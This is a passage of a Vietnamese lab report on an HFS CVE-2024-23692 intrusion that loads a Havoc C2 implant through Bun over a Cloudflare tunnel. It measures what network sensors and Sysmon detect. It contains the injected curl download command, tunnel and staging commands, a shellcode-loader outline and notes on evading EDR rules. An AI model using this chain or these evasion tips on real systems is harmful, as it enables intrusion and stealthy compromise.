# Mục 4.9 cho báo cáo (Word): Kịch bản 9 — Mô phỏng HTTPS: network thấy gì, agent thấy gì

Bổ sung chương 4, **sau mục 4.8** (báo cáo hiện có 4.1–4.8: 4.7 "Phát hiện SYN flood",
4.8 "Điều tra lỗi 502 và quản lý case"), nên mục này đánh số **4.9**. Phần "Ghi chú cho người duyệt" không đưa vào báo cáo.

Ảnh dùng: `evidence/s7-03-poc.png` … `evidence/s7-06-whoami.png` (Hình 4.9-1…4, lần chạy 1) và
`evidence/s7-08-so-alerts-tls.png`, `evidence/s7-09-hunt-sysmon-cmd.png`, `evidence/s7-10-hunt-sysmon-curl.png`,
`evidence/s7-11-hunt-sysmon-bun.png` (Hình 4.9-5…8, lần chạy 2). Số liệu chi tiết: `src/scenarios/s7/readme.md`,
`evidence/s7-findings.md`, `evidence/s7-elastic-evasion.md`.

---

## 4.9. Kịch bản 9: Mô phỏng HTTPS — network thấy gì, agent thấy gì

### 4.9.1. Mục tiêu

Khi kẻ tấn công đưa **file staging** ra sau **HTTPS** (Cloudflare Quick Tunnel) và dùng **C2 Havoc** qua TLS, câu hỏi đặt ra
cho người phòng thủ là: cảm biến mạng còn thấy gì, và agent trên máy thấy gì? Kịch bản này trả lời bằng một chuỗi
xâm nhập thật: khai thác web server **HFS 2.3m** trên Windows 10 (CVE-2024-23692), nạp C2 **Havoc** bằng **Bun**
(runtime JavaScript có chữ ký số — BYOSI), rồi kiểm tra session qua HTTPS.

- Nạn nhân: **Windows 10** (DESKTOP-A0IFTCS) chạy HFS 2.3m cổng 80, Sysmon + Elastic Agent.
- Kẻ tấn công: **Ubuntu 24.04 WSL2** trên chính máy host (không dùng Kali); staging qua Cloudflare Quick Tunnel, C2 Havoc TLS trực tiếp tới listener WSL (vẫn qua host forwarding/NAT trên VMnet2).
- Câu hỏi điều tra: khi staging và C2 đều dùng HTTPS thì **Suricata/Zeek/PCAP** còn bắt được gì (DNS? TLS metadata? nội dung?), và **Sysmon/Elastic Agent** thấy gì (command line, tiến trình, hash)?
- Câu hỏi evasion: dữ liệu 27/12/2026 — khi Elastic Defend còn license — cho thấy BYOSI có né được EDR không?

Kỹ thuật ATT&CK: **T1190** Exploit Public-Facing Application; **T1059.007** JavaScript (Bun); **T1105** Ingress Tool
Transfer; **T1071.001** Web Protocols; **T1573** Encrypted Channel.

### 4.9.2. Ngữ cảnh và mô hình triển khai

Lab dùng hai dải: **VMnet2** `192.168.100.0/24` — cảm biến ens224 thấy mọi gói trên dải này; và **VMnet8**
`192.168.182.0/24` — dùng cho quản trị, Elastic Agent/Fleet và tới Security Onion `192.168.182.10`. Để kiểm chứng
khả năng thấy TLS, kịch bản được chạy hai lần trong ngày 02/01/2027:

- **Lần chạy 1 (10:30–11:14 giờ VN):** Windows 10 dùng default gateway `192.168.182.2` (VMnet8); TLS ra Internet đi theo đường này nên không qua ens224. Kết quả: 89 alert/6 nhóm và `zeek.ssl` = 0; Hình 4.9-1…4 lấy từ lần chạy này.
- **Lần chạy 2 (13:58–14:03 giờ VN, tức 06:58–07:03Z):** default gateway chuyển sang `192.168.100.1` (VMnet2); host Windows làm NAT cho `192.168.100.0/24` (forwarding VMnet2, Wi-Fi và WSL). VMnet8 vẫn giữ địa chỉ `192.168.182.130` và DNS `192.168.182.2` nhưng bỏ default gateway, đủ để Elastic Agent tới `192.168.182.10`. Lần này staging dùng tunnel mới `completed-instantly-plenty-sydney.trycloudflare.com`; Hình 4.9-5…8 lấy từ lần chạy này.

| Thành phần | Vai trò |
|---|---|
| Windows 10 (192.168.100.130 / 192.168.182.130) | HFS :80, Sysmon + Elastic Agent; default route qua VMnet2 (lần 2); VMnet8 giữ kết nối Fleet/SO |
| Security Onion (192.168.182.10, ens224) | Suricata, Zeek, PCAP trên dải VMnet2; quản trị qua VMnet8 |
| WSL2 Ubuntu 24.04 (172.22.72.179) | attacker: PoC HFS, staging :8080, Havoc HTTPS :443 |
| Host NAT/forwarding trên Windows | NAT cho 192.168.100.0/24 ra Internet; forwarding VMnet2 + Wi-Fi + WSL |
| Cloudflare Quick Tunnel | staging `https://completed-instantly-plenty-sydney.trycloudflare.com` → localhost:8080 |
| Havoc HTTPS listener | `https://172.22.72.179:443` (HostBind/Hosts = 172.22.72.179), C2 trực tiếp tới listener WSL (vẫn qua host forwarding/NAT) |

**Mô hình:** kẻ tấn công gọi PoC tới `http://192.168.100.130/?search=...` (HTTP plaintext trên VMnet2 → cảm biến thấy
request khai thác); `stage.bat`, Bun, loader và shellcode được tải qua **HTTPS** tới hostname Cloudflare; Demon kết nối
**HTTPS trực tiếp** tới listener Havoc trên WSL `172.22.72.179:443` (vẫn qua host forwarding/NAT; "trực tiếp" ở đây là không qua Cloudflare). Traffic của Elastic Agent tới Fleet/SO đi qua VMnet8 nên không đi qua ens224. Cảm biến thấy vì traffic nằm trên VMnet2; host NAT/forwarding là đường đi, không phải cơ chế che TLS. Nếu default route qua VMnet8, host vẫn NAT/forward nhưng ens224 không thấy (lần 1).
DNS của máy gồm `192.168.100.1` (VMnet2) và `192.168.182.2` (VMnet8); trong lần chạy 2, DNS `.100.1` không phản hồi và
Windows phân giải tên qua `.182.2`, nhưng các truy vấn gửi tới `.100.1` vẫn phát ra trên VMnet2 (xem 4.9.6).

### 4.9.3. Quy trình triển khai

#### 4.9.3.1. Chuẩn bị nạn nhân

Cài HFS 2.3m, bật Server cổng 80 dưới user `windows`. Giữ Sysmon + Elastic Agent. License trial Elastic hết hạn 29/12/2026
nên Elastic Defend không còn sinh alert trong lần chạy 02/01; Elastic Agent vẫn gửi log (bản ghi mới nhất trong cửa sổ
quan sát: 07:17:45Z), còn phần telemetry chi tiết của chuỗi đến từ Sysmon. Lần chạy 2, Windows 10 có hai NIC: Ethernet0
`192.168.182.130/24` (VMnet8, không default gateway) và Ethernet1 `192.168.100.130/24` (VMnet2, gateway `192.168.100.1`).

#### 4.9.3.2. Hạ tầng tấn công: staging qua Cloudflare, C2 Havoc TLS trực tiếp tới listener WSL

Trên WSL2:

    cd ~/s7stage && python -m http.server 8080           # staging
    cloudflared tunnel --url http://localhost:8080        # staging tunnel

Cloudflare trả về hostname staging dạng `https://<...>.trycloudflare.com`; lần chạy 2 dùng
`https://completed-instantly-plenty-sydney.trycloudflare.com`. `stage.bat` có **một biến** `BASE` (URL tunnel staging) —
mỗi lần tạo tunnel mới chỉ sửa dòng này; `bun_loader.js` nhận URL shellcode qua `process.argv[2]`; `stage.bat` tự detach,
chống chạy chồng và tự xoá lock quá 120s.

Havoc dùng listener HTTPS: **HostBind/Hosts = 172.22.72.179**, **PortBind/PortConn = 443**, `Secure = true`; Demon sinh từ
listener → `demon.x64.bin` → `xor_pack.py` → `demon.x64.bin.xor` (XOR key `S7K3y-2026`). Khác với staging, **C2 không đi
qua Cloudflare tunnel**: Demon kết nối trực tiếp tới listener trên WSL `https://172.22.72.179:443`; đường đi vẫn là Windows →
`192.168.100.1` (host, VMnet2) → host forwarding/NAT → WSL. Vì đoạn Windows–host nằm trên VMnet2 và TLS kết thúc ở Havoc,
chứng chỉ TLS của Havoc nằm trên đường của ens224 và bị Suricata bắt; nếu C2 đi qua Cloudflare, cảm biến chỉ thấy TLS tới
Cloudflare và SNI `trycloudflare`, không thấy chứng chỉ Havoc.

#### 4.9.3.3. Khai thác và nạp C2 (HTTPS)

1. PoC gửi **1 request GET** tới HFS (SSTI CVE-2024-23692) chứa lệnh `cmd /c curl -s -o C:\Users\windows\stage.bat https://completed-instantly-plenty-sydney.trycloudflare.com/stage.bat`.
2. `stage.bat` tải (HTTPS) Bun, `bun_loader.js`, `run_bun.bat`, rồi chạy `bun.exe run bun_loader.js https://.../demon.x64.bin.xor`.
3. Bun dùng FFI giải mã XOR, `VirtualAllocExNuma` vùng RWX, `memcpy`, gọi shellcode qua callback `EnumUILanguagesW`.
4. Demon kết nối C2 qua **HTTPS trực tiếp** tới `172.22.72.179:443` (vẫn qua host forwarding/NAT); trong lần chạy 2, agent Havoc **37FAD510** đăng ký lúc 07:02:49Z, `whoami` (BOF) lúc 07:02:57Z.

![Hình 4.9-1: PoC HFS](evidence/s7-03-poc.png)

*Hình 4.9-1: PoC HFS lần chạy 1 — lệnh whoami trả về desktop-a0iftcs\windows (evidence/s7-03-poc.png).*

![Hình 4.9-2: log staging](evidence/s7-04-flow.png)

*Hình 4.9-2: Log staging lần chạy 1 — các GET /stage.bat, /bun_loader.js, /run_bun.bat và /demon.x64.bin.xor (evidence/s7-04-flow.png).*

#### 4.9.3.4. Kiểm tra session C2

**Lần chạy 1.** Havoc client: Agent **34F90928** authenticated as `DESKTOP-A0IFTCS\windows`, Internal `192.168.182.130`,
External `172.22.64.1`, Process `bun.exe\7116`. Các hành động (giờ VN): `screenshot` 10:59:22; `download
C:\Users\windows\bun_loader.js` (1,82 kB); `whoami` (BOF, không tạo cmd.exe) 11:13:20; `bofbelt help` 11:14:14; `bofbelt`
(BOF) 11:17:22 (Windows 10 Education 19045, user windows thuộc BUILTIN\Administrators, High Mandatory Level, AV/EDR: Windows
Defender + Elastic Security, UAC bật). ExternalIP `172.22.64.1` cho thấy C2 lần này đến từ gateway WSL/host (VMnet8),
không qua ens224.

**Lần chạy 2.** Agent **37FAD510** xuất hiện trong teamserver: `bun.exe` PID **8828**, ExternalIP **192.168.100.130**,
Internal `192.168.182.130`, elevated. Đăng ký 07:02:49Z; `whoami` (BOF) 07:02:57Z xác nhận user windows thuộc
`BUILTIN\Administrators`, High Mandatory Level; `bofbelt` (BOF) 07:03:02Z cho biết Windows 10 Education 19045, UAC bật
(`EnableLUA=1`, `ConsentPromptBehaviorAdmin=5`), AV/EDR đăng ký Windows Defender + Elastic Security, hai NIC
`192.168.182.130`/`192.168.100.130`. Sau đó: `screenshot` 07:03:59Z; download `C:\Users\windows\Desktop\desktop.ini`
(282 B) 07:28:09Z. ExternalIP `192.168.100.130` cho thấy C2 đi ra từ NIC VMnet2; host forwarding giữ nguyên source (không SNAT cho flow này), khớp với thời điểm
alert Havoc TLS xuất hiện (07:02:50Z). Số liệu agent 37FAD510 lấy từ teamserver log/DB; Hình 4.9-3, 4.9-4 minh hoạ
session lần chạy 1.

#### 4.9.3.5. Truy vấn kiểm chứng (Hunt/ES)

    event.dataset: "zeek.ssl" and source.ip: 192.168.100.130
    event.dataset: "zeek.conn" and source.ip: 192.168.100.130
      and destination.port: 443
    event.dataset: "zeek.dns" and dns.query.name: *trycloudflare*
    rule.name: "ET ATTACK_RESPONSE Havoc/Sliver Framework TLS
      Certificate Observed"
    rule.name: "ET HUNTING TryCloudFlare Domain in TLS SNI"
    rule.name: "ET WEB_SPECIFIC_APPS Rejetto HTTP File Server Template
      Injection (CVE-2024-23692)"
    event.code: 1 and process.name: "bun.exe"
    event.code: 1 and process.command_line: *trycloudflare*

Trong lần chạy 2, truy vấn `zeek.ssl` trả về bản ghi TLS từ nạn nhân (lần 1 bằng 0); các alert TLS SNI và Havoc TLS
nằm trong Hình 4.9-5.

![Hình 4.9-3: Havoc client lần chạy 1](evidence/s7-05-session-download.png)

*Hình 4.9-3: Havoc client lần chạy 1 — agent 34F90928, bun.exe PID 7116, danh sách agent và ảnh chụp màn hình (evidence/s7-05-session-download.png).*

![Hình 4.9-4: Havoc console lần chạy 1](evidence/s7-06-whoami.png)

*Hình 4.9-4: Havoc console lần chạy 1 — agent 34F90928, download bun_loader.js và whoami (evidence/s7-06-whoami.png).*

### 4.9.4. Kết quả và đánh giá

Đo ngày **02/01/2027**; các mốc UTC. Kết quả dưới đây là **lần chạy 2** (default route VMnet2); lần chạy 1 dùng làm đối chứng.

| Hạng mục | Lần chạy 1 — HTTPS theo default route VMnet8 | Lần chạy 2 — HTTPS qua VMnet2 (host NAT) |
|---|---|---|
| SO Alerts | 89 alert / 6 nhóm; không có nhóm TLS | 106 alert / 7 nhóm; 3 Havoc TLS + 18+18 TLS SNI (Hình 4.9-5) |
| TLS trên ens224 | `zeek.ssl` = 0; `zeek.conn` 443 = 0 | `zeek.ssl` có bản ghi; TLS SNI trycloudflare + chứng chỉ Havoc |
| C2 agent — ExternalIP | 34F90928: `172.22.64.1` | 37FAD510: `192.168.100.130` |
| Hệ quả | Cảm biến mù với HTTPS | Thấy TLS metadata/cert; **không thấy nội dung** |

Các bản ghi `zeek.ssl`/`zeek.conn` còn gồm TLS nền của Windows; bằng chứng tấn công là các alert TLS SNI trycloudflare và
chứng chỉ Havoc.

| Lớp | Thấy gì (lần chạy 2) | Số liệu / bằng chứng |
|---|---|---|
| Network — DNS | Thấy truy vấn DNS tới miền trycloudflare gửi tới DNS `192.168.100.1` trên VMnet2 | 26 alert DNS (Hình 4.9-5); DNS `.100.1` không trả lời nên tên được phân giải qua `.182.2` (VMnet8) |
| Network — khai thác HFS | Thấy request/response HTTP plaintext (SSTI CVE-2024-23692) trên VMnet2 | 16 alert CVE-2024-23692, 21 alert Rejetto response, 4 alert curl User-Agent (Hình 4.9-5) |
| Network — TLS staging | Thấy TLS tới Cloudflare, SNI `trycloudflare` | 18 alert `TryCloudFlare Domain in TLS SNI` + 18 alert `trycloudflare .com Domain in TLS SNI` (Hình 4.9-5) |
| Network — TLS C2 | Thấy chứng chỉ TLS của Havoc/Sliver; **không thấy nội dung** | 3 alert `Havoc/Sliver Framework TLS Certificate Observed` (Hình 4.9-5); nguồn `172.22.72.179:443` → `192.168.100.130:63672` lúc 07:02:50Z; TLS vẫn mã hoá |
| Agent — Sysmon | Thấy command line, PID/parent, hash, user, integrity của chuỗi HFS → cmd → curl → bun | 3 ảnh Hunt (Hình 4.9-6…8); chi tiết ở bảng telemetry bên dưới |
| Agent — Elastic Defend/Agent | Lần 02/01 không có alert Defend; 27/12 (còn license) thấy 7 alert/5 rule — xem 4.9.5 | Elastic Defend 0 alert trong lần 02/01 (license hết hạn 29/12/2026); `endpoint.events` ghi 1.261 event trong 06:45–07:15Z nhưng dừng ở 06:57:34Z, trước khi chuỗi bắt đầu 06:58:11Z; Elastic Agent vẫn gửi log (mới nhất 07:17:45Z) |
| C2 session | Havoc tạo session mới trên `bun.exe` | Lần 2: Agent 37FAD510, `bun.exe` PID 8828, ExternalIP `192.168.100.130`; `whoami` 07:02:57Z, `bofbelt` 07:03:02Z, `screenshot` 07:03:59Z, download `desktop.ini` (282 B) 07:28:09Z. Lần 1: Agent 34F90928, `bun.exe` PID 7116 (Hình 4.9-3, 4.9-4) |

![Hình 4.9-5: SO Alerts TLS](evidence/s7-08-so-alerts-tls.png)

*Hình 4.9-5: SO Alerts (cửa sổ 1 giờ) — 106 alert / 7 nhóm, 40 Critical/High, có 3 alert Havoc/Sliver TLS Certificate và 18+18 alert TLS SNI trycloudflare (evidence/s7-08-so-alerts-tls.png).*

Telemetry Sysmon của lần chạy 2 (Hunt, giờ UTC) được tóm tắt trong bảng dưới; Hình 4.9-6…8 là ảnh Hunt tương ứng.

| Tiến trình | Chuỗi tiến trình và thời điểm (UTC) | Trường telemetry nổi bật |
|---|---|---|
| cmd.exe (PID 9212) | HFS `hfs.exe` (PID 11984) → `cmd.exe` (PID 9212), 07:01:28.832 | `cmd /c curl -s -o C:\Users\windows\stage.bat https://.../stage.bat`; user `windows`; Integrity `High`; SHA256 `36FFFAB2…BC6C` |
| curl.exe (PID 7064) | `cmd.exe` (PID 9212) → `curl.exe` (PID 7064), 07:01:29.456 | `curl -s -o C:\Users\windows\stage.bat https://.../stage.bat`; curl 8.13.0; user `windows`; Integrity `High`; SHA256 `00CF4D47…F40C` |
| bun.exe (PID 8828) | `cmd.exe` (PID 4684, `stage.bat --bg`) → `bun.exe` (PID 8828), 07:02:33.492 | `"C:\Program Files\Bun\bun.exe" run "C:\Users\windows\bun_loader.js" "https://.../demon.x64.bin.xor"`; Bun 1.5.0 (Oven); Integrity `High`; SHA256 `19C7F6A9…0734E` |

Hunt còn hiển thị `ProcessGuid`, `LogonId 0x1d57e`, `TerminalSessionId 1`, `FileVersion`/`Company`. Các hash đầy đủ nằm trong
ba ảnh Hunt; bảng trên rút gọn hash.

![Hình 4.9-6: Hunt Sysmon cmd](evidence/s7-09-hunt-sysmon-cmd.png)

*Hình 4.9-6: Hunt Sysmon — cmd.exe PID 9212 (parent hfs.exe 11984) tải stage.bat qua tunnel trycloudflare (evidence/s7-09-hunt-sysmon-cmd.png).*

![Hình 4.9-7: Hunt Sysmon curl](evidence/s7-10-hunt-sysmon-curl.png)

*Hình 4.9-7: Hunt Sysmon — curl.exe PID 7064 (parent cmd 9212) tải stage.bat từ cùng URL (evidence/s7-10-hunt-sysmon-curl.png).*

![Hình 4.9-8: Hunt Sysmon bun](evidence/s7-11-hunt-sysmon-bun.png)

*Hình 4.9-8: Hunt Sysmon — bun.exe PID 8828 (parent cmd 4684, stage.bat --bg) chạy bun_loader.js và tải demon.x64.bin.xor (evidence/s7-11-hunt-sysmon-bun.png).*

#### 4.9.4.1. Kết luận — network thấy gì

Khi TLS đi qua VMnet2, network **thấy TLS metadata**: SNI `trycloudflare` của staging (18+18 alert) và **chứng chỉ TLS
Havoc/Sliver** của C2 trực tiếp tới listener WSL (3 alert; vẫn qua host forwarding/NAT); `zeek.ssl` có bản ghi (lần 1 bằng 0). Network **không thấy nội dung**: TLS vẫn
mã hoá, PCAP chỉ có ciphertext. Sự khác biệt giữa lần 1 và lần 2 cho thấy **route quyết định khả năng quan sát**: cùng
một chuỗi, nếu TLS đi qua VMnet8 thì ens224 mù; khi đi qua VMnet2 thì thấy. Nếu C2 đặt sau Cloudflare tunnel, cảm biến
chỉ thấy TLS tới Cloudflare/SNI, không thấy chứng chỉ Havoc; trong lab, C2 Havoc là TLS trực tiếp tới listener WSL (vẫn qua host forwarding/NAT) nên chứng chỉ Havoc lộ.

#### 4.9.4.2. Kết luận — agent thấy gì

Agent cho biết **phần mà network không thấy**: command line đầy đủ (URL tunnel, `stage.bat`, `bun_loader.js`,
`demon.x64.bin.xor`), tiến trình `cmd.exe` → `curl.exe` → `bun.exe`, PID/parent, SHA256, user, Integrity High. Trong lần
chạy này, Elastic Defend **không có alert** và `endpoint.events` **không phủ chuỗi** (dừng ở 06:57:34Z, trước khi chuỗi bắt
đầu 06:58:11Z); do license trial hết hạn — Sysmon là nguồn thực tế cho chuỗi; đánh giá EDR/evasion dùng dữ liệu 27/12/2026 khi license còn hiệu lực (4.9.5). `whoami`/`bofbelt` chạy BOF trong `bun.exe` không sinh command line/tiến trình mới — Sysmon mù ở đó, cần EDR/behavior.

#### 4.9.4.3. Kết luận chung

HTTPS không xoá dấu vết, chỉ chuyển dấu vết: network bắt DNS/khai thác plaintext và TLS metadata (SNI, chứng chỉ) khi
traffic qua cảm biến; agent bắt command line, hash và tiến trình. Vì vậy không thể chỉ dựa vào một lớp. Giới hạn của lần
chạy: nội dung HTTPS không được giải mã; Elastic Defend lần 02/01 hết license (đối chiếu 27/12 ở 4.9.5); endpoint events có
khoảng trống; DNS `.100.1` không phản hồi. Cần bảo đảm traffic đi qua sensor và giữ cả telemetry Sysmon lẫn EDR.

### 4.9.5. Evasion — đối chiếu EDR khi license còn hiệu lực (27/12/2026)

Lần chạy 02/01 không có alert Elastic Defend vì license trial hết hạn 29/12/2026. Tuy nhiên, cùng chuỗi HFS → BYOSI (Bun) →
Havoc đã chạy ngày 27/12/2026 (đường nội bộ 192.168.100.1) khi Elastic Defend 9.4.5 còn license; policy
`elastic-defend-endpoints`, `windows.malware.mode = detect`, behavior + memory protection vẫn bật. Dữ liệu dưới đây dùng cho
đánh giá evasion, không trộn với số liệu network/TLS của lần 02/01.

Trong cửa sổ 12:20–12:55Z, Elastic Defend sinh 7 alert / 5 rule:

| Rule | Thời điểm (UTC) | Loại / executable |
|---|---|---|
| Suspicious PowerShell Execution | 12:33:58 | behavior — powershell.exe (thử `--ps`) |
| Shellcode API behavior from a signed module | 12:34:58 | behavior — `C:\Users\windows\bun.exe` |
| Windows.Trojan.Generic | 12:35:01, 12:39:45, 12:51:49 | memory_signature — `bun.exe` (3 alert) |
| Library Loaded via a CallBack Function | 12:51:47 | behavior — `C:\Program Files\Bun\bun.exe` |
| Execution from Suspicious Stack Trailing Bytes | 12:51:47 | behavior — `C:\Program Files\Bun\bun.exe` |

Các alert đều có `event.type` chứa `allowed` (detect, không chặn); C2 vẫn ESTABLISHED. Policy được đặt detect thay vì prevent để HFS
chạy, nên kết luận là EDR **phát hiện được**, không phải "EDR thất bại".

BYOSI tránh được một số rule cụ thể: bỏ PowerShell (`--ps` chỉ bắn 1 alert); chuyển Deno → Bun (rule `Suspicious JavaScript
Execution via Deno` không bắn; cửa sổ Deno 11:20–11:31Z có 72 alert endpoint, trong đó 7 alert của rule Deno); đưa `bun.exe` vào
`C:\Program Files\Bun\` (rule signed-module hết bắn; cần quyền admin — token HFS không tự ghi được Program Files). Không
tránh được: `Windows.Trojan.Generic` (memory signature, 3 alert), `Library Loaded via a CallBack Function` và `Execution from
Suspicious Stack Trailing Bytes` (12:51Z). Cả ngày 27/12 có 265 alert endpoint (gồm các lần thử msf/meterpreter unsigned, Deno,
Bun; không cùng cửa sổ).

Vì vậy không thể nói BYOSI "qua mặt EDR": nó chỉ đổi nhóm rule bị bắt; hành vi và bộ nhớ vẫn bị EDR thấy. Dữ liệu 27/12 cho
thấy EDR phát hiện được chuỗi khi còn license; lần 02/01 chỉ mất alert EDR do license, không phải do kỹ thuật đã né được EDR.

### 4.9.6. Giới hạn

- Nội dung HTTPS không được giải mã; báo cáo chỉ dựa vào DNS, alert và TLS metadata. `zeek.ssl` trong cửa sổ kiểm tra
  không có SNI/JA3 (trường rỗng); SNI `trycloudflare` được ghi nhận qua alert Suricata `... TLS SNI`. Báo cáo không kết
  luận dựa trên JA3.
- License Elastic trial hết hạn 29/12/2026 → lần 02/01 Elastic Defend không có alert; `endpoint.events` dừng ở 06:57:34Z,
  không phủ chuỗi bắt đầu 06:58:11Z; Elastic Agent vẫn gửi log. Đánh giá EDR/evasion dùng dữ liệu 27/12/2026 khi license
  còn hiệu lực (4.9.5).
- DNS server `192.168.100.1` của host không phản hồi; Windows phân giải tên qua `192.168.182.2` (VMnet8). Cảm biến vẫn thấy
  các truy vấn DNS gửi tới `.100.1` phát ra trên VMnet2 (26 alert) nhưng không thấy phản hồi. Muốn thấy đủ DNS và TLS trên
  VMnet2 cần DNS server hoạt động trên dải này.
- Discovery đã chạy ở cả hai lần (screenshot, whoami, bofbelt, download file); exfil dữ liệu lớn chưa chạy. Lần 1 tải
  `bun_loader.js`; lần 2 tải `desktop.ini` (282 B).
- Kịch bản không đo trường hợp C2 nằm sau Cloudflare tunnel. Lần chạy này C2 Havoc là TLS trực tiếp tới listener trên WSL
  (`172.22.72.179:443`), **vẫn qua host forwarding/NAT trên VMnet2**; TLS kết thúc ở Havoc nên ens224 thấy chứng chỉ Havoc.
  Với default route VMnet2, nếu C2 đi qua Cloudflare, ens224 chỉ thấy SNI/cert Cloudflare, không thấy chứng chỉ Havoc; nếu
  default route VMnet8, cả hai đều không qua ens224 (lần 1).

## Ghi chú cho người duyệt (không đưa vào báo cáo)

- Số liệu lấy từ SO/ES ngày 02/01/2027. Lần 1: 03:30–04:14Z, 89 alert/6 nhóm, `zeek.ssl` = 0, agent 34F90928
  (ExternalIP 172.22.64.1). Lần 2: 06:58–07:03Z, SO Alerts 106 alert/7 nhóm/40 Critical-High (Hình 4.9-5),
  agent 37FAD510 (ExternalIP 192.168.100.130); 06:50–07:10Z có 358 bản ghi `zeek.ssl` từ 192.168.100.130.
- Ảnh SO Alerts được chụp khi cửa sổ 1 giờ hiển thị 106 alert; truy vấn ES lại sau đó trong cùng cửa sổ cho số lớn hơn
  (293 alert) do dữ liệu được nạp bù trong lúc ES phục hồi. Báo cáo dùng số trên ảnh chụp; các số 3 Havoc,
  18+18 TLS SNI, 26 DNS, 16 CVE, 21 Rejetto response, 4 curl đều khớp Hình 4.9-5.
- Ảnh 4.9-1…4 là lần chạy 1; ảnh 4.9-5…8 là lần chạy 2. Agent 37FAD510 của lần 2 chưa có ảnh client Havoc — xác nhận
  bằng teamserver log/DB: HostBind/Hosts 172.22.72.179, PortBind/PortConn 443, `bun.exe` PID 8828, đăng ký 07:02:49Z,
  `whoami` BOF 07:02:57Z.
- Lần 2: `bofbelt` 07:03:02Z (Win10 Education 19045, `EnableLUA=1`, `ConsentPromptBehaviorAdmin=5`, AV/EDR Windows
  Defender + Elastic Security, NIC .182.130/.100.130); `screenshot` 07:03:59Z; download `desktop.ini` 282 B lúc 07:28:09Z.
  Process list của `bofbelt` có `hfs.exe` 11984, `cmd.exe` 4684 (`stage.bat --bg`), `bun.exe` 8828. BOF chạy inline
  (`COMMAND_INLINEEXECUTE`) nên không có process create trong Sysmon.
- Lần 1: `bofbelt help` 11:14:14, `bofbelt` (BOF) 11:17:22; bản nháp cũ ghi nhầm 11:14:14 và "IsLocalAdmin" — đã sửa theo
  log (whoami xác nhận user windows thuộc `BUILTIN\Administrators`, High Mandatory Level).
- Cấu hình C2: listener đang dùng là `meow` — HTTPS `https://172.22.72.179:443` (Hosts = 172.22.72.179), tức C2
  **trực tiếp tới WSL, không qua Cloudflare tunnel**; traffic vẫn qua host forwarding/NAT trên VMnet2. Staging mới là
  `https://completed-instantly-plenty-sydney.trycloudflare.com`. Bản nháp cũ ghi C2 qua Cloudflare tunnel là không khớp
  với cấu hình/alert hiện tại và đã được sửa trong mục 4.9.
- Cảm biến thấy vì theo dõi đoạn Windows–host trên VMnet2; host NAT/forwarding không che TLS. Nếu default route VMnet8
  (lần 1), host vẫn NAT/forward nhưng ens224 không thấy.
- Sysmon (06:58–07:05Z): 447 event.code 1 (Process Create) + 456 event.code 5 (Process Terminate); `cmd.exe` PID 9212,
  `curl.exe` PID 7064, `bun.exe` PID 8828; hash đầy đủ:
  cmd 36FFFAB256A48C6FB76A4D1199193195E7707E9019414AC87572C3DBC810BC6C;
  curl 00CF4D4700642EE5D0B3496A2F9720714249A2DDC49B59A55A03F2047EB6F40C;
  bun 19C7F6A954E07AF88D7BD7DBBEF6FC8F77A361A2DBD0D1D96F45CB45D0734E.
- Elastic (lần 02/01): `endpoint.events` 1.261 event (06:45–07:15Z), event cuối 06:57:34Z; Elastic Defend alerts = 0; bản ghi
  `elastic_agent` mới nhất 07:17:45Z. DNS `.100.1` timeout (nslookup), `.182.2` phân giải được; 26 alert DNS trên ảnh.
- EDR/evasion (27/12/2026, trước khi license hết hạn): Elastic Defend 9.4.5, policy detect; 12:20–12:55Z = 7 alert/5 rule
  (nguồn ES `.ds-logs-endpoint.alerts-*`; event.type allowed); Deno 11:20–11:31Z = 72 alert endpoint, trong đó 7 alert rule
  Deno; cả ngày 27/12 = 265 alert. Nguồn: `evidence/s7-elastic-evasion.md`, `s7-findings.md` §5. Chỉ dùng host telemetry
  27/12 cho evasion; không trộn số liệu network 27/12 vào 4.9.
- Snapshot ổn định đã tạo: Windows 10 và Security Onion `S7-TLS-ready-2027-01-02` (host NAT không nằm trong snapshot).
